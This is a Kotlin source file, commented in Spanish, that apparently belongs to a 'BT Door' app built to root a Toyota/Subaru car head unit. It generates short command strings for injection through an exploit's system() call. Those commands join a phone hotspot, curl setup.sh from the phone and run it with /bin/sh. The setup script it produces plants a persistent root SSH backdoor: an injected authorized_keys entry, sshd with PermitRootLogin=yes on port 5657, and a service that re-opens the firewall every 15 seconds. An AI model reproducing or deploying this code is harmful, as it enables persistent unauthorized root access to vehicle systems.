package com.toyobaru.btdoor.post

/**
 * Generadores del canal post-exploit (puro JVM, testeable):
 *  - wifiJoinRounds: cadena de comandos ≤55 chars (system() del exploit lo
 *    exige: ≤56 con NUL) para que la HU entre al hotspot del móvil.
 *  - setupSh: script de live-door PERSISTENTE (authorized_keys en /home/root,
 *    sshd.socket, firewall con re-insert ~15 s, WiFi persistente).
 *
 * Evidencia 22-dic incorporada (rootfs v14 local + Toyobaru-Wide-Open
 * rmroller/hp3721, hardware 2023 TG1CMM160-770):
 *  - home real de root = /home/root (/root es symlink; passwd home=/home/root).
 *  - sshd.socket/sshd@.service existen pero NO habilitados; host keys en imagen.
 *  - sshd_config stock: PermitRootLogin no; AuthorizedKeysFile .ssh/authorized_keys.
 *  - El filtrado runtime real es un blob libiptc (tcf_network_manager) que
 *    re-sobrescribe reglas → la persistencia eficaz es re-insert periódico
 *    (~15 s) tipo gr86-ssh-firewall de rmroller.
 * La regla de oro (backup full verificado antes) vive en el plan de banco.
 */
object ScriptGen {
    const val CMD_MAX = 55 // system(): ≤55 chars + NUL ≤ 56 (0x38)
    const val DEFAULT_PORT = 8000

    data class WifiConfig(
        val ssid: String,
        val psk: String,
        val iface: String = "mlan0",
        val phoneIp: String,
        val port: Int = DEFAULT_PORT,
        val confPath: String = "/tmp/w",
        val scriptPath: String = "/tmp/s",
    )

    fun checkCmd(cmd: String): String? {
        if (cmd.isEmpty()) return "vacío"
        if (cmd.length > CMD_MAX) return "${cmd.length} chars > $CMD_MAX"
        if (cmd.any { it.code > 0x7F }) return "no ASCII"
        return null
    }

    fun validateRounds(rounds: List<String>): String? {
        rounds.forEachIndexed { i, r ->
            checkCmd(r)?.let { return "R${i + 1}: $it: '$r'" }
        }
        return null
    }

    /** Rounds de wifi-join: config → supplicant → DHCP → downloader → exec. */
    fun wifiJoinRounds(cfg: WifiConfig): List<String> = listOf(
        "echo 'network={ssid=\"${cfg.ssid}\" psk=\"${cfg.psk}\"}'>${cfg.confPath}",
        "wpa_supplicant -B -i ${cfg.iface} -c ${cfg.confPath}",
        "udhcpc -i ${cfg.iface}",
        "curl -o ${cfg.scriptPath} http://${cfg.phoneIp}:${cfg.port}/setup.sh",
        "/bin/sh ${cfg.scriptPath}",
    )

    /** Variante script (por si el banco consigue un primitivo de ejecución única). */
    fun wifiScript(cfg: WifiConfig): String {
        val sb = StringBuilder()
        sb.append("#!/bin/sh\n")
        sb.append("# BT Door wifi.sh — rounds de wifi-join como script alternativo\n")
        wifiJoinRounds(cfg).forEachIndexed { i, r ->
            val err = checkCmd(r)
            sb.append("# R").append(i + 1).append(" (").append(r.length).append(" chars")
            if (err != null) sb.append(" — EXCEDE: ").append(err)
            sb.append(")\n").append(r).append("\n")
        }
        return sb.toString()
    }

    fun validatePubkey(pk: String): String? {
        if (pk.isEmpty()) return "vacía"
        if (!pk.startsWith("ssh-") && !pk.startsWith("ecdsa-")) {
            return "debe empezar por ssh-* / ecdsa-*"
        }
        if (pk.contains('\n') || pk.contains('\r') || pk.contains('\'') ||
            pk.contains('"') || pk.contains('\\')
        ) {
            return "contiene caracteres prohibidos (salto de línea/comillas/backslash)"
        }
        if (pk.split(" ").size < 2) return "formato: <tipo> <clave> [comentario]"
        return null
    }

    /**
     * setup.sh de live-door. Hechos [V] 22-dic en rootfs v14: sshd.socket +
     * sshd@.service existen en /lib/systemd/system pero NO están habilitados;
     * home real de root = /home/root (/root symlink); host keys de sshd ya en
     * imagen; sshd_config stock PermitRootLogin no. Firewall runtime real =
     * blob libiptc (tcf_network_manager) [V 22-dic rmroller] → unidad de
     * re-insert ~15 s en vez de iptables one-shot.
     */
    fun setupSh(cfg: WifiConfig, pubkey: String): String {
        validatePubkey(pubkey)?.let { throw IllegalArgumentException("pubkey inválida: $it") }
        return """#!/bin/sh
# BT Door setup.sh — live-door PERSISTENTE (generado por la app)
# Regla de oro: backup full verificado ANTES de ejecutar esta ruta.
# Evidencia 22-dic: tras flash ambos slots A/B quedan espejados (sin slot stock
# de recuperación) — el backup es el único plan.
echo "[setup] inicio"
# home real de root = /home/root [V 22-dic rootfs v14: /root es symlink, passwd home=/home/root]
mkdir -p /home/root/.ssh
echo '$pubkey' >> /home/root/.ssh/authorized_keys
chmod 700 /home/root/.ssh
chmod 600 /home/root/.ssh/authorized_keys
# sshd.socket existe en la imagen pero NO está habilitado [V 22-dic rootfs v14]
systemctl enable sshd.socket 2>/dev/null || ln -sf /lib/systemd/system/sshd.socket /etc/systemd/system/sockets.target.wants/sshd.socket
systemctl start sshd.socket 2>/dev/null || /usr/sbin/sshd -p 5657 -o PermitRootLogin=yes &
# Firewall: el filtrado runtime real es un blob libiptc (tcf_network_manager) que
# re-sobrescribe reglas [V 22-dic rmroller] → persistencia = re-insert cada ~15 s
# (patrón gr86-ssh-firewall de rmroller, adaptado con fallback busybox).
cat > /usr/bin/toyobaru-ssh-firewall.sh <<'EOFSH'
#!/bin/sh
while true; do
  /usr/sbin/iptables -C INPUT -p tcp --dport 5657 -j ACCEPT 2>/dev/null || /usr/sbin/iptables -I INPUT 1 -p tcp --dport 5657 -j ACCEPT 2>/dev/null
  /usr/sbin/iptables -C INPUT -p icmp -j ACCEPT 2>/dev/null || /usr/sbin/iptables -I INPUT 1 -p icmp -j ACCEPT 2>/dev/null
  /usr/sbin/ip6tables -C INPUT -p tcp --dport 5657 -j ACCEPT 2>/dev/null || /usr/sbin/ip6tables -I INPUT 1 -p tcp --dport 5657 -j ACCEPT 2>/dev/null
  busybox iptables -C INPUT -p tcp --dport 5657 -j ACCEPT 2>/dev/null || busybox iptables -I INPUT 1 -p tcp --dport 5657 -j ACCEPT 2>/dev/null
  busybox iptables -C INPUT -p icmp -j ACCEPT 2>/dev/null || busybox iptables -I INPUT 1 -p icmp -j ACCEPT 2>/dev/null
  sleep 15
done
EOFSH
chmod 755 /usr/bin/toyobaru-ssh-firewall.sh
cat > /etc/systemd/system/toyobaru-ssh-firewall.service <<'EOFS'
[Unit]
Description=BT Door keep SSH 5657 open (supera reload libiptc del vendor)
After=firewall.service tcf_network_manager.service tcf_smartphone_networkmanager.service network.target

[Service]
Type=simple
ExecStart=/usr/bin/toyobaru-ssh-firewall.sh
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOFS
systemctl enable toyobaru-ssh-firewall.service 2>/dev/null || ln -sf /etc/systemd/system/toyobaru-ssh-firewall.service /etc/systemd/system/multi-user.target.wants/toyobaru-ssh-firewall.service
systemctl start toyobaru-ssh-firewall.service 2>/dev/null || nohup /usr/bin/toyobaru-ssh-firewall.sh >/dev/null 2>&1 &
# WiFi persistente: conf a /data + unidad de arranque
if [ -f ${cfg.confPath} ]; then cp ${cfg.confPath} /data/wifi.conf; echo "[setup] wifi conf -> /data/wifi.conf"; else echo "[setup] AVISO: ${cfg.confPath} no existe — wifi no persistente"; fi
cat > /lib/systemd/system/wifi-join.service <<'EOFW'
[Unit]
Description=BT Door wifi join persistente
After=network.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/bin/sh -c 'wpa_supplicant -B -i mlan0 -c /data/wifi.conf || wpa_supplicant -B -i wlan0 -c /data/wifi.conf; udhcpc -i mlan0 || udhcpc -i wlan0'

[Install]
WantedBy=multi-user.target
EOFW
systemctl enable wifi-join.service 2>/dev/null || ln -sf /lib/systemd/system/wifi-join.service /etc/systemd/system/multi-user.target.wants/wifi-join.service
echo "[setup] fin — tras reboot: SSH root en :5657 (live-door)"
"""
    }
}